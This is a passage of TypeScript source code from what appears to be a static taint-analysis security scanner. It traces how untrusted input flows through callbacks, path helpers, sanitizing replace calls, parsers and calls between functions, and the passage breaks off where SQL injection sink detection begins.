                    value: objEval.value
                      ? appendStep(objEval.value, {
                          role: 'propagator',
                          label: 'Resolved through Promise .then() callback',
                          file: curFile.path,
                          line: nodeLine(onFulfilled),
                          snippet: nodeText(curCode, onFulfilled).slice(0, 120),
                        })
                      : null,
                    props: objEval.props,
                    provenHtmlSanitized: objEval.provenHtmlSanitized,
                  };
                  if (firstParam.type === 'Identifier' && typeof firstParam.name === 'string') {
                    if (propagated.value) cbEnv.vars.set(firstParam.name, propagated.value);
                    if (propagated.props) cbEnv.props.set(firstParam.name, propagated.props);
                    if (propagated.provenHtmlSanitized) cbEnv.provenHtmlSanitizedVars.add(firstParam.name);
                  } else if (firstParam.type === 'ObjectPattern') {
                    for (const p of (firstParam.properties as AstNode[] | undefined) || []) {
                      if (p.type !== 'ObjectProperty') continue;
                      const keyName = String((p.key as AstNode | undefined)?.name || '');
                      const localName = String((p.value as AstNode | undefined)?.name || keyName);
                      if (!keyName || !localName) continue;
                      if (propagated.props?.has(keyName)) {
                        cbEnv.vars.set(localName, cloneTaint(propagated.props.get(keyName)!));
                      } else if (propagated.value) {
                        cbEnv.vars.set(localName, cloneTaint(propagated.value));
                      }
                    }
                  }
                }
                const nextStack = new Set(callStack);
                nextStack.add(cbId);
                const cbRet = analyzeBody(
                  currentMod,
                  onFulfilled.body as AstNode,
                  cbEnv,
                  depth + 1,
                  nextStack,
                  isFrontendCtx,
                  isBackendCtx,
                  enclosingOwnerName,
                );
                if (cbRet.value || (cbRet.props && cbRet.props.size > 0) || cbRet.provenHtmlSanitized) {
                  return cbRet;
                }
              }
            }
            return { value: null };
          }

          // path.basename(x) — strips separators, but does NOT alone prove directory confinement or symlink safety
          if ((calleeText === 'path.basename' || calleeText === 'basename') && args.length >= 1) {
            const inner = evaluateExpr(args[0], curEnv);
            if (inner.value) {
              const next = appendStep(inner.value, {
                role: 'propagator',
                label: 'Stripped path separators with path.basename() (still requires canonical resolve + boundary/symlink check)',
                file: curFile.path,
                line: nodeLine(expr),
                snippet: nodeText(curCode, expr).slice(0, 120),
              });
              next.pathState.usedBasenameOnly = true;
              return { value: next };
            }
            return { value: null };
          }

          // path.resolve(base, userPath) / path.join(base, userPath) / path.normalize(userPath)
          const pathHelper = callee?.type === 'MemberExpression'
            ? (/\bpath\b/.test(nodeText(curCode, callee.object as AstNode)) ? mName : null)
            : callee?.type === 'Identifier' && new RegExp(`(?:import\\s*\\{[^}]*\\b${calleeText}\\b[^}]*\\}\\s*from|\\{[^}]*\\b${calleeText}\\b[^}]*\\}\\s*=\\s*require\\()\\s*['"](?:node:)?path['"]`).test(curCode) ? calleeText : null;
          if (pathHelper === 'resolve' || pathHelper === 'join' || pathHelper === 'normalize') {
            const found = combineTaint(args.map((a) => evaluateExpr((a.type === 'SpreadElement' ? a.argument : a) as AstNode, curEnv).value));
            if (found) {
              const next = appendStep(found, {
                role: 'propagator',
                label: `Constructed filesystem path via path.${pathHelper}()`,
                file: curFile.path,
                line: nodeLine(expr),
                snippet: nodeText(curCode, expr).slice(0, 120),
              });
              // `path.join(DIR, name)`: only `..` could have led out of DIR.
              if (pathHelper === 'join' && next.pathState.noDotDot && !evaluateExpr(args[0], curEnv).value) seal(next, ['path']);
              if (pathHelper === 'resolve' || pathHelper === 'normalize') {
                next.pathState.isResolvedOrNormalized = true;
                if (args.length >= 2) {
                  next.pathState.baseDirExpr = nodeText(curCode, args[0]);
                }
              }
              return { value: next };
            }
            return { value: null };
          }

          if (/^(?:replace|replaceAll)$/.test(mName ?? '') && callee?.type === 'MemberExpression' && args[0]?.type === 'RegExpLiteral' && /\\[rn]|\\s|\[\^/.test(String(args[0].pattern))) {
            const inner = evaluateExpr(callee.object as AstNode, curEnv);
            if (inner.value) {
              const next = cloneTaint(inner.value);
              next.sanitizedFor.add('log');
              return { value: next };
            }
          }

          // `.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')` leaves only literal characters for a pattern.
          if (/^(?:replace|replaceAll)$/.test(mName ?? '') && callee?.type === 'MemberExpression' && args[0]?.type === 'RegExpLiteral' && /^\[(?=.*\.)(?=.*\*)(?=.*\+)(?=.*\()/.test(String(args[0].pattern)) && getStringValue(args[1]) === '\\$&') {
            const inner = evaluateExpr(callee.object as AstNode, curEnv);
            if (inner.value) return { value: seal(cloneTaint(inner.value), ['code']) };
          }

          // `.replace(/[&<>"']/g, fn)` or `.replace(/</g, '&lt;')` encodes markup.
          if (mName === 'replace' && callee?.type === 'MemberExpression' && args.length >= 2 && args[0].type === 'RegExpLiteral') {
            const pattern = String(args[0].pattern);
            if ((/\[[^\]]*<[^\]]*\]/.test(pattern) && !/script/i.test(pattern)) || /^['"]&lt;['"]$/.test(nodeText(curCode, args[1]))) {
              const inner = evaluateExpr(callee.object as AstNode, curEnv);
              if (!inner.value) return { value: null };
              const next = cloneTaint(inner.value);
              next.sanitizedFor.add('html');
              return { value: next, provenHtmlSanitized: true };
            }
          }
          // `page.replace('{{name}}', input)`: the inserted text is part of the result.
          if (/^(?:replace|replaceAll)$/.test(mName ?? '') && callee?.type === 'MemberExpression' && args.length === 2 && !/Function/.test(args[1].type)) {
            const put = evaluateExpr(args[1], curEnv).value;
            if (put) {
              const into = nodeText(curCode, callee.object as AstNode);
              const next = combineTaint([evaluateExpr(callee.object as AstNode, curEnv).value, cloneTaint(put)])!;
              if (/html|page|template|markup/i.test(into) || new RegExp(`\\b${into.replace(/[^\w$]/g, '.')}\\s*=[^;\\n]*\\.html\\b`).test(curCode)) next.inHtml = true;
              return { value: next };
            }
          }
          // Frontend untrusted API response (`res.json()`, `response.text()`) & URLSearchParams.get() & FormData.get()
          if (isFrontendCtx && callee?.type === 'MemberExpression') {
            const objEval = evaluateExpr(callee.object as AstNode, curEnv);
            if (mName === 'get' && objEval.value) {
              return {
                value: appendStep(objEval.value, {
                  role: 'propagator',
                  label: `Read parameter via .get(${args[0] ? nodeText(curCode, args[0]) : ''})`,
                  file: curFile.path,
                  line: nodeLine(expr),
                  snippet: nodeText(curCode, expr).slice(0, 120),
                }),
              };
            }
            if ((mName === 'json' || mName === 'text') && /\b(?:res|response|resp)\b/i.test(nodeText(curCode, callee.object as AstNode))) {
              return {
                value: makeSourceTaint(
                  `API response (${calleeText}())`,
                  curFile,
                  nodeLine(expr),
                  nodeText(curCode, expr),
                ),
              };
            }
            // String transformations preserve taint (trim, toLowerCase, replace, slice, concat, substring)
            if (
              mName &&
              ['trim', 'toLowerCase', 'toUpperCase', 'slice', 'substring', 'substr', 'concat', 'replace', 'split', 'join'].includes(mName) &&
              objEval.value
            ) {
              return { value: objEval.value };
            }
          } else if (callee?.type === 'MemberExpression') {
            // `Object.keys(body).filter((k) => ALLOWED.includes(k))` leaves nothing but the names of the list.
            if (mName === 'filter' && keepsListed(args[0], curCode, getModLists(currentMod))) return { value: null };
            // Backend string transformations preserve taint
            const objEval = evaluateExpr(callee.object as AstNode, curEnv);
            if (
              mName &&
              ['trim', 'toLowerCase', 'toUpperCase', 'slice', 'substring', 'substr', 'concat', 'replace', 'split', 'join', 'replaceAll', 'trimStart', 'trimEnd', 'padStart', 'normalize', 'filter', 'reverse', 'sort', 'flat', 'valueOf'].includes(mName) &&
              objEval.value
            ) {
              // These throw unless the value is a string, so it cannot be a query-operator object afterwards.
              if (/^(?:trim|trimStart|trimEnd|toLowerCase|toUpperCase|replace|replaceAll|split|substring|substr|padStart|normalize)$/.test(mName)) {
                const next = cloneTaint(objEval.value);
                next.sanitizedFor.add('nosql');
                return { value: next };
              }
              if (mName === 'join') return { value: seal(cloneTaint(objEval.value), ['nosql']) };
              return { value: objEval.value };
            }
          }

          // A match whose pattern takes anything (`.*`, `[^...]`) hands the input on; `\d+` does not.
          const matched = mName !== 'match' ? '' : args[0]?.type === 'RegExpLiteral' ? String(args[0].pattern)
            : args[0]?.type === 'Identifier' ? curEnv.localRegexes.get(String(args[0].name)) ?? getModRegexes(currentMod).get(String(args[0].name)) ?? '' : '';
          if (/(?<!\\)(?:\.|\[\^[^\]]*\])[*+]/.test(matched)) {
            const value = evaluateExpr((callee as AstNode).object as AstNode, curEnv).value;
            if (value) return { value: cloneTaint(value) };
          }

          // Reading a parsed XML document: `doc.root().childNodes()[1].text()`
          if (isMember && mName && /^(?:root|childNodes|child|text|get|find|attr|value|getElementsByTagName|item|toString)$/.test(mName) && /['"](?:libxmljs2?|@?xmldom(?:\/xmldom)?)['"]/.test(curCode)) {
            const value = evaluateExpr((callee as AstNode).object as AstNode, curEnv).value;
            if (value) return { value: cloneTaint(value) };
          }
          // `Body.parse(req.body)` hands on what the schema leaves as free text.
          if (isMember && args.length >= 1 && /^(?:safeParse|parse|validate)(?:Async|Sync)?$/.test(mName ?? '')) {
            const value = wholeOf(evaluateExpr(args[0], curEnv));
            const schema = value && schemas.of(curFile.path, curCode, (callee as AstNode).object as AstNode);
            if (schema) {
              if (!schema.text && schema.fields.size === 0) return { value: null };
              const next = cloneTaint(value);
              next.fields = schema.text ? undefined : schema.fields;
              if (!schema.objects) next.sanitizedFor.add('nosql');
              else if (!schema.text) next.open = schema.open;
              return { value: next };
            }
          }
          // Parsers and copies hand the same untrusted data on.
          if (/^(?:JSON\.parse|JSON\.stringify|Buffer\.(?:from|concat)|jwt\.decode|qs\.parse|querystring\.parse|url\.parse|URL\.parse|structuredClone|libxmljs2?\.parse(?:Xml|XmlString|Html|HtmlString))$/.test(calleeText) && args.length >= 1) {
            const value = wholeOf(evaluateExpr(args[0], curEnv));
            if (!value) return { value: null };
            const next = cloneTaint(value);
            // Parsing rebuilds objects from text, so an earlier string-only proof no longer holds.
            if (/^(?:JSON|jwt|qs)\.(?:parse|decode)$/.test(calleeText)) next.sanitizedFor.delete('nosql');
            if (/^url\.parse$/i.test(calleeText)) next.sanitizedFor.add('nosql');
            return { value: next };
          }
          // Rendering a template keeps the text of the template itself.
          if (/^(?:ejs|pug|jade|nunjucks|[mM]ustache|Eta|eta)\.(?:render|renderString)$/.test(calleeText) && args.length >= 1) {
            const value = evaluateExpr(args[0], curEnv).value;
            return { value: value ? cloneTaint(value) : null };
          }
          if (calleeText === 'eval' && args.length >= 1) {
            const value = evaluateExpr(args[0], curEnv).value;
            return { value: value ? { ...cloneTaint(value), certainty: 'potential' } : null };
          }
          // The keys are the client's only when all of the form or body is copied; in `FIELDS.map((f) => [f, body[f]])` they are ours.
          if (calleeText === 'Object.fromEntries' && args.length >= 1) {
            const value = wholeOf(evaluateExpr(args[0], curEnv));
            if (!value) return { value: null };
            return /^req\.(?:body|query)$/.test(value.sourceLabel) ? { value: cloneTaint(value) } : { value: null, props: new Map([['*', cloneTaint(value)]]) };
          }
          // `'... '.concat(input)` and `util.format('... %s', input)` build one text out of all parts.
          if (calleeText === 'util.format' || (mName === 'concat' && isBackendCtx)) {
            const value = combineTaint([...(mName === 'concat' ? [(callee as AstNode).object as AstNode] : []), ...args].map((a) => evaluateExpr(a, curEnv).value));
            if (value) return { value: cloneTaint(value) };
          }
          if (calleeText === 'Object.assign') {
            return { value: combineTaint(args.map((a) => evaluateExpr(a, curEnv).value)) };
          }
          // Verifying a token throws unless it is a string.
          if (/(?:jwt|jsonwebtoken|jose)\w*\.(?:verify|jwtVerify)$/i.test(calleeText) && args[0]?.type === 'Identifier') {
            applyGuardToEnv(curEnv, { kind: 'nosql-scalar', varName: String(args[0].name), negated: false });
          }
          // `list.push(input)` makes the list carry the input.
          const pushed = isMember && (mName === 'push' || mName === 'unshift') ? unwrapTsExpr(callee.object as AstNode) : undefined;
          if (pushed?.type === 'Identifier') {
            const added = combineTaint(args.map((a) => wholeOf(evaluateExpr((a.type === 'SpreadElement' ? a.argument : a) as AstNode, curEnv))));
            if (added) curEnv.vars.set(String(pushed.name), combineTaint([curEnv.vars.get(String(pushed.name)), added])!);
            return { value: null };
          }

          // A local Map carries what was put into it.
          const holder = isMember && (mName === 'set' || mName === 'get') ? unwrapTsExpr(callee.object as AstNode) : undefined;
          if (holder?.type === 'Identifier' && new RegExp(`\\b${holder.name}\\s*=\\s*new (?:Weak)?Map\\b`).test(curCode)) {
            if (mName === 'get') {
              const held = curEnv.vars.get(String(holder.name));
              return { value: held ? cloneTaint(held) : null };
            }
            const value = args[1] ? evaluateExpr(args[1], curEnv).value : null;
            if (value) curEnv.vars.set(String(holder.name), cloneTaint(value));
            return { value: null };
          }

          if (isMember && mName && ['get', 'getAll', 'shift', 'pop', 'at'].includes(mName) && (/(?:^|\.)(?:formData|form|searchParams|parts|segments|query|params)$/i.test(nodeText(curCode, callee.object as AstNode))
            // `const data = await request.formData(); data.get('name')`
            || (/^get(?:All)?$/.test(mName) && args.length === 1 && getStringValue(args[0]) !== null && curEnv.vars.get(nodeText(curCode, callee.object as AstNode))?.sourceLabel === 'req.body'))) {
            const inner = evaluateExpr(callee.object as AstNode, curEnv);
            if (inner.value) return { value: inner.value };
          }

          // `for (const [name, value] of formData.entries())`
          if (isMember && args.length === 0 && /^(?:entries|keys|values)$/.test(mName ?? '')) {
            const inner = evaluateExpr((callee as AstNode).object as AstNode, curEnv);
            if (inner.value) return { value: cloneTaint(inner.value) };
          }

          if (/^Object\.(?:entries|keys|values)$/.test(calleeText) && args.length >= 1) {
            const res = evaluateExpr(args[0], curEnv);
            // The names in `{ name: input }` are the program's own.
            return { value: calleeText === 'Object.keys' ? res.value : wholeOf(res) };
          }

          // `handlers[action](input)`: any function of the table may run.
          const dispatched = callee?.type === 'Identifier' ? curEnv.localFns.get(String(callee.name)) : callee;
          const table = dispatched?.type === 'MemberExpression' && dispatched.computed && getMemberName(dispatched) === null && (dispatched.property as AstNode).type !== 'NumericLiteral' ? unwrapTsExpr(dispatched.object as AstNode) : undefined;
          const tabled = table?.type === 'Identifier' && depth < budget.maxDepth ? tableFunctions(currentMod, String(table.name)) : [];
          if (tabled.length > 0) {
            const results = tabled.map((name) => evaluateExpr({
              ...expr,
              dispatched: true,
              callee: { ...dispatched, computed: false, property: { ...(dispatched!.property as AstNode), type: 'Identifier', name } },
            } as AstNode, curEnv));
            const value = combineTaint(results.map((r) => r.value));
            if (value) value.certainty = 'potential';
            return { value };
          }

          // Closure-aware local helper call (`const searchCriteria = () => ...; searchCriteria()`)
          if (
            callee?.type === 'Identifier' &&
            typeof callee.name === 'string' &&
            curEnv.localFns.has(callee.name) &&
            curEnv.localFns.get(callee.name)!.type !== 'MemberExpression' &&
            depth < budget.maxDepth &&
            budget.callInvocations < budget.maxCalls &&
            !isBudgetExhausted(budget)
          ) {
            const localFnNode = curEnv.localFns.get(callee.name)!;
            const localFnId = `${curFile.path}::local::${callee.name}@${nodeLine(localFnNode)}`;
            if (!callStack.has(localFnId) && localFnNode.body) {
              budget.callInvocations++;
              // A callback received as an argument still sees the scope it was written in.
              const origin = callbackScopes.get(localFnNode);
              const closureEnv = cloneEnv(origin?.env ?? curEnv);
              const fnParams = (localFnNode.params as AstNode[] | undefined) || [];
              const argEvals = args.map((a) => evaluateExpr(a, curEnv));
              for (let i = 0; i < fnParams.length; i++) {
                const param = fnParams[i];
                const argEval = argEvals[i];
                if (!argEval) continue;
                if (param.type === 'Identifier' && typeof param.name === 'string') {
                  if (argEval.value) closureEnv.vars.set(param.name, cloneTaint(argEval.value));
                  if (argEval.props) closureEnv.props.set(param.name, argEval.props);
                }
              }
              const nextStack = new Set(callStack);
              nextStack.add(localFnId);
              const ret = analyzeBody(
                origin?.mod ?? currentMod,
                localFnNode.body as AstNode,
                closureEnv,
                depth + 1,
                nextStack,
                isFrontendCtx,
                isBackendCtx,
                origin ? origin.owner : enclosingOwnerName,
              );
              if (ret.value || (ret.props && ret.props.size > 0) || ret.provenHtmlSanitized) {
                return ret;
              }
            }
          }

          // Bounded Inter-Procedural Static Call Resolution (same file, instance methods, re-exports, tsconfig aliases)
          if (depth >= budget.maxDepth) {
            const resolvedAtLimit = resolveStaticCallee(graph, currentMod, callee, enclosingOwnerName);
            if (resolvedAtLimit) {
              budget.flowsSkippedDueToBudgets++;
            }
          } else if (!isBudgetExhausted(budget)) {
            if (budget.callInvocations >= budget.maxCalls) {
              budget.flowsSkippedDueToBudgets++;
              recordRuntimeBudget(
                budget,
                `Call-graph edge budget (${budget.maxCalls} edges) exceeded; further inter-procedural hops skipped`,
              );
            } else {
              const argEvals = args.map((a) => evaluateExpr(a, curEnv));
              const argTexts = args.map((a) => nodeText(curCode, a).trim());
              const anyArgTainted = argEvals.some(
                (ae) => ae.value !== null || (ae.props && ae.props.size > 0),
              );
              const passesRequestObj = argTexts.some(
                (t) => isRequestName(t, curEnv),
              );
              const resolved = resolveStaticCallee(graph, currentMod, callee, enclosingOwnerName);
              if (resolved && !callStack.has(resolved.fn.id)) {
                // Trace into callee whenever an argument is tainted, a request object is forwarded,
                // it's a zero-arg helper (which may read/return untrusted source data), or it's in the same file.
                if (
                  anyArgTainted ||
                  passesRequestObj ||
                  args.length === 0 ||
                  // An inline callback brings the input of the scope around it.
                  ((curEnv.vars.size > 0 || curEnv.props.size > 0 || curEnv.requestAliases.size > 0) && args.some((a) => /^(?:Arrow)?FunctionExpression$/.test(a.type))) ||
                  resolved.fn.file.path === curFile.path
                ) {
                  if (isBackendCtx && isUncheckedDeepMerge(resolved.fn.file.content, resolved.fn)) {
                    const merged = argEvals.slice(1).map(wholeOf).find((tv) => tv && /^req\.body/.test(tv.sourceLabel) && isUnsanitizedFor(tv, 'code'));
                    if (merged) emitPollution(merged, curFile, nodeLine(expr), nodeCol(expr), nodeText(curCode, expr), `${resolved.fn.name}()`);
                  }
                  if (resolved.fn.file.path !== curFile.path) {
                    budget.crossFileCallInvocations++;
                  }
                  const calleeEnv = createEmptyEnv();
                  const fnParams = resolved.fn.params;
                  calleeEnv.unowned = curEnv.unowned;
                  calleeEnv.params = new Set(fnParams.filter((p) => p.type === 'Identifier').map((p) => String(p.name)));
                  const receiver = (callee as AstNode).object as AstNode | undefined;
                  // A method sees what its object holds, and may change it.
                  const self = !resolved.fn.ownerObject ? '' : receiver?.type === 'ThisExpression' ? 'this' : receiver?.type === 'Identifier' ? String(receiver.name) : '';
                  if (self && curEnv.props.has(self)) calleeEnv.props.set('this', new Map(curEnv.props.get(self)!));
                  // `new Job(input).run()`: run the constructor to learn which fields hold input.
                  if (receiver?.type === 'NewExpression') {
                    const fields = fieldsOf(receiver, curEnv);
                    if (fields) calleeEnv.props.set('this', fields);
                  }

                  for (let i = 0; i < fnParams.length; i++) {
                    const param = fnParams[i];
                    const argEval = argEvals[i];
                    const argTxt = argTexts[i] || '';
                    if (
                      param.type === 'Identifier' &&
                      typeof param.name === 'string' &&
                      isRequestName(argTxt, curEnv)
                    ) {
                      calleeEnv.requestAliases.add(param.name);
                    }
                    if (!argEval) continue;
                    const bindStep = (tv: TaintValue, pName: string) =>
                      appendStep(tv, {
                        role: 'propagator',
                        label: `Passed to ${resolved.fn.ownerObject ? `${resolved.fn.ownerObject}.` : ''}${resolved.fn.name}(${pName}) in ${resolved.fn.file.path}`,
                        file: curFile.path,
                        line: nodeLine(expr),
                        snippet: nodeText(curCode, expr).slice(0, 120),
                      });

                    if (param.type === 'Identifier' && typeof param.name === 'string') {
                      if (argEval.value) {
                        calleeEnv.vars.set(param.name, bindStep(argEval.value, param.name));
                      }
                      if (argEval.props && argEval.props.size > 0) {
                        const mapped = new Map<string, TaintValue>();
                        for (const [k, tv] of argEval.props.entries()) {
                          mapped.set(k, bindStep(tv, `${param.name}.${k}`));
                        }
                        calleeEnv.props.set(param.name, mapped);
                      }
                      if (argEval.provenHtmlSanitized) {
                        calleeEnv.provenHtmlSanitizedVars.add(param.name);
                      }
                    } else if (param.type === 'ObjectPattern') {
                      for (const p of (param.properties as AstNode[] | undefined) || []) {
                        if (p.type !== 'ObjectProperty') continue;
                        const keyName = String((p.key as AstNode | undefined)?.name || '');
                        const localName = String((p.value as AstNode | undefined)?.name || keyName);
                        if (!keyName || !localName) continue;
                        if (argEval.props?.has(keyName)) {
                          calleeEnv.vars.set(localName, bindStep(argEval.props.get(keyName)!, localName));
                        } else if (argEval.value) {
                          calleeEnv.vars.set(localName, bindStep(argEval.value, localName));
                        }
                      }
                    } else if (param.type === 'RestElement') {
                      const all = combineTaint(argEvals.slice(i).map(wholeOf));
                      const name = String((param.argument as AstNode).name ?? '');
                      if (all && name) calleeEnv.vars.set(name, bindStep(all, name));
                    } else if (param.type === 'AssignmentPattern') {
                      const leftParam = param.left as AstNode | undefined;
                      if (leftParam?.type === 'Identifier' && typeof leftParam.name === 'string') {
                        if (argEval.value) calleeEnv.vars.set(leftParam.name, bindStep(argEval.value, leftParam.name));
                        if (argEval.props) calleeEnv.props.set(leftParam.name, argEval.props);
                        if (argEval.provenHtmlSanitized) calleeEnv.provenHtmlSanitizedVars.add(leftParam.name);
                      }
                    }
                  }

                  // `each(value, (x) => sink(x))`: the callee runs the function it was given, which still sees this scope.
                  args.forEach((a, i) => {
                    const fnArg = unwrapTsExpr(a);
                    const param = fnParams[i];
                    if (param?.type !== 'Identifier' || !fnArg || !/^(?:Arrow)?FunctionExpression$/.test(fnArg.type)) return;
                    calleeEnv.localFns.set(String(param.name), fnArg);
                    callbackScopes.set(fnArg, { mod: currentMod, env: curEnv, owner: enclosingOwnerName });
                  });

                  const nextStack = new Set(callStack);
                  nextStack.add(resolved.fn.id);
                  const { ret, env: ran } = analyzeOnce(expr, `${resolved.fn.id}|${depth}|${isFrontendCtx}|${isBackendCtx}`, calleeEnv, () => analyzeBody(
                    resolved.targetMod,
                    resolved.fn.body,
                    calleeEnv,
                    depth + 1,
                    nextStack,
                    isFrontendCtx || classifyFileLayer(resolved.fn.file) !== 'backend',
                    isBackendCtx || classifyFileLayer(resolved.fn.file) !== 'frontend',
                    resolved.fn.ownerObject,
                  ));
                  if (self && ran.props.get('this')?.size) curEnv.props.set(self, new Map(ran.props.get('this')!));
                  if (ret.value) {
                    return {
                      value: appendStep(ret.value, {
                        role: 'propagator',
                        label: `Returned from ${resolved.fn.ownerObject ? `${resolved.fn.ownerObject}.` : ''}${resolved.fn.name}()`,
                        file: resolved.fn.file.path,
                        line: resolved.fn.line,
                        snippet: nodeText(curCode, expr).slice(0, 120),
                      }),
                      props: ret.props,
                      provenHtmlSanitized: ret.provenHtmlSanitized,
                    };
                  }
                  if (ret.props && ret.props.size > 0) {
                    return { value: null, props: ret.props, provenHtmlSanitized: ret.provenHtmlSanitized };
                  }
                  if (ret.provenHtmlSanitized) {
                    return { value: null, provenHtmlSanitized: true };
                  }
                }
              } else if ((anyArgTainted || curEnv.vars.size > 0 || curEnv.props.size > 0 || curEnv.requestAliases.size > 0 || mName === 'forEach' || mName === 'map' || mName === 'reduce' || mName === 'on') && depth < budget.maxDepth && !isBudgetExhausted(budget)) {
                // Propagate enclosing tainted closure into inline callbacks (setTimeout, nextTick, forEach/map, custom wrappers)
                const isCollectionCallback =
                  isMember && mName !== null && ['forEach', 'map', 'flatMap', 'filter', 'reduce'].includes(mName);
                const receiverEval = isCollectionCallback
                  ? evaluateExpr(callee.object as AstNode, curEnv)
                  : { value: null };
                let cbResult: EvalResult = { value: null };
                for (const arg of args) {
                  const fnArg = unwrapTsExpr(arg);
                  if (
                    !fnArg ||
                    (fnArg.type !== 'ArrowFunctionExpression' && fnArg.type !== 'FunctionExpression') ||
                    !fnArg.body
                  ) {
                    continue;
                  }
                  const cbId = `${curFile.path}::cb@${nodeLine(fnArg)}`;
                  if (callStack.has(cbId)) continue;
                  const cbEnv = cloneEnv(curEnv);
                  if (isCollectionCallback && receiverEval.value) {
                    // `reduce((text, item) => ...)`
                    const firstP = ((fnArg.params as AstNode[] | undefined) || [])[mName === 'reduce' ? 1 : 0];
                    bindPattern(firstP, { value: cloneTaint(receiverEval.value) }, cbEnv, nodeLine(fnArg), nodeText(curCode, fnArg).slice(0, 120));
                  }
                  const cbParams = (fnArg.params as AstNode[] | undefined) || [];
                  // `req.on('data', (chunk) => ...)`: the raw request body, piece by piece.
                  if (isBackendCtx && mName === 'on' && getStringValue(args[0]) === 'data' && cbParams[0] && isRequestName(nodeText(curCode, (callee as AstNode).object as AstNode), curEnv)) {
                    bindPattern(cbParams[0], { value: seal(makeSourceTaint('req.body', curFile, nodeLine(fnArg), nodeText(curCode, expr)), ['nosql']) }, cbEnv, nodeLine(fnArg), nodeText(curCode, fnArg).slice(0, 120));
                  }
                  // `dns.lookup(host, (err, address) => ...)`: whoever picks the name picks the address.
                  if (/(?:^|\.)(?:lookup|resolve[46]?)$/.test(calleeText) && /['"](?:node:)?dns(?:\/promises)?['"]/.test(curCode) && argEvals[0]?.value && cbParams[1]) {
                    bindPattern(cbParams[1], { value: cloneTaint(argEvals[0].value) }, cbEnv, nodeLine(fnArg), nodeText(curCode, fnArg).slice(0, 120));
                  }
                  const nextStack = new Set(callStack);
                  nextStack.add(cbId);
                  const { ret, env: ranIn } = analyzeOnce(fnArg, `${depth}|${isFrontendCtx}|${isBackendCtx}|${enclosingOwnerName}`, cbEnv, () => analyzeBody(
                    currentMod,
                    fnArg.body as AstNode,
                    cbEnv,
                    depth + 1,
                    nextStack,
                    isFrontendCtx,
                    isBackendCtx,
                    enclosingOwnerName,
                  ));
                  exportAssignments(fnArg, ranIn, curEnv);
                  if (isCollectionCallback && (mName === 'map' || mName === 'flatMap' || (mName === 'reduce' && args[1]?.type !== 'NumericLiteral')) && ret.value) {
                    cbResult = ret;
                  }
                }
                if (cbResult.value) return cbResult;
              }
            }
          }

          // `withLayout(html)`, a function handed in from elsewhere, puts the page into a frame.
          if (callee?.type === 'Identifier' && args.length === 1 && /render|layout|wrap|frame|sidebar|header|footer/i.test(calleeText) && !/escape|sanit|clean|purif/i.test(calleeText)) {
            const inner = evaluateExpr(args[0], curEnv).value;
            if (inner?.inHtml) return { value: cloneTaint(inner) };
          }
          return { value: null };
        }

        // 12. JSXAttribute (`dangerouslySetInnerHTML`) handled during AST walk below
        return { value: null };
      };

      /** Runs the constructor behind `new X(input)` to learn which fields of the object hold input. */
      const fieldsOf = (made: AstNode, curEnv: TaintEnv): Map<string, TaintValue> | undefined => {
        const args = (made.arguments as AstNode[] | undefined) ?? [];
        if (args.length === 0 || depth >= budget.maxDepth || isBudgetExhausted(budget)) return undefined;
        const values = args.map((a) => evaluateExpr(a, curEnv));
        if (!values.some((v) => wholeOf(v))) return undefined;
        const ctor = resolveConstructor(graph, currentMod, made.callee as AstNode);
        if (!ctor || callStack.has(`new ${ctor.mod.file.path}::${ctor.owner}`)) return undefined;
        const env = createEmptyEnv();
        const fields = new Map<string, TaintValue>();
        ctor.params.forEach((param, i) => {
          // `constructor(private name: string)` stores the argument by itself.
          const target = (param.type === 'TSParameterProperty' ? param.parameter : param) as AstNode;
          const name = target.type === 'AssignmentPattern' ? target.left as AstNode : target;
          if (!values[i]) return;
          bindPattern(name, values[i], env, nodeLine(made), nodeText(curCode, made).slice(0, 120));
          const held = param.type === 'TSParameterProperty' ? wholeOf(values[i]) : null;
          if (held) fields.set(String(name.name), cloneTaint(held));
        });
        if (fields.size) env.props.set('this', fields);
        const { env: ran } = analyzeOnce(made, `new|${depth}|${isFrontendCtx}|${isBackendCtx}`, env, () => analyzeBody(
          ctor.mod, ctor.body, env, depth + 1, new Set([...callStack, `new ${ctor.mod.file.path}::${ctor.owner}`]), isFrontendCtx, isBackendCtx, ctor.owner));
        const held = ran.props.get('this');
        return held?.size ? new Map([...held].map(([k, v]) => [k, cloneTaint(v)])) : undefined;
      };

      const checkSinkCallOrNew = (
        sinkMod: ParsedModule,
        node: AstNode,
        curEnv: TaintEnv,
        feCtx: boolean,
        beCtx: boolean,
      ) => {
        const sFile = sinkMod.file;
        const sCode = sFile.content;
        const callee = node.callee as AstNode | undefined;
        const args = (node.arguments as AstNode[] | undefined) || [];
        const calleeName = callee?.type === 'Identifier' ? String(callee.name) : '';
        const isMember = callee?.type === 'MemberExpression' || callee?.type === 'OptionalMemberExpression';
        const isCall = node.type === 'CallExpression' || node.type === 'OptionalCallExpression';
        const mName = isMember ? getMemberName(callee) : null;
        const objName = isMember ? nodeText(sCode, callee.object as AstNode) : '';
        const line = nodeLine(node);
        const col = nodeCol(node);
        const fullSnippet = nodeText(sCode, node).slice(0, 160);
        // `res.status(200).send()` has the same receiver as `res.send()`.
        let receiver = isMember ? (callee.object as AstNode) : undefined;
        while (receiver?.type === 'CallExpression' && /^(?:status|type|code|header|set|contentType)$/.test(getMemberName(receiver.callee as AstNode) ?? '')) {
          receiver = (receiver.callee as AstNode).object as AstNode;
        }
        const receiverName = receiver ? nodeText(sCode, receiver) : '';
        // Fastify sends a string as text/plain unless the handler says HTML.
        /** A method of the project itself: what it does with the value is followed inside it. */
        const ownMethod = isMember ? resolveStaticCallee(graph, sinkMod, callee, enclosingOwnerName) : null;
        const isResponseReceiver = /^(?:res|response)$/i.test(receiverName) || (/^reply$/i.test(receiverName) && /text\/html/i.test(sCode.split('\n').slice(Math.max(0, line - 7), line + 1).join(' ')));

        // ── SINK 1: SQL Injection ──────────────────────────────────────────────
        if (
          beCtx &&
          node.type === 'CallExpression' &&
          mName &&
          // `this.chatService.query(...)` is the project's own service, not a database handle.
          !/^this\.(?!\w*(?:db|sql|database|prisma|orm|query|pool|conn))\w*(?:service|controller|use_?case|interactor)\./i.test(nodeText(sCode, node.callee as AstNode)) &&
          (['query', 'execute', '$queryRawUnsafe', '$executeRawUnsafe', 'whereRaw', 'orWhereRaw', 'havingRaw', 'orderByRaw', 'joinRaw'].includes(mName) ||
            (mName === 'raw' && /^(?:knex|db|trx)$/i.test(objName)) ||
            (!ownMethod && /^(?:all|get|run|each|exec|prepare|one|oneOrNone|none|many|manyOrNone|any|result|multi|multiResult|unsafe|raw|fetchrow)$/.test(mName)) ||
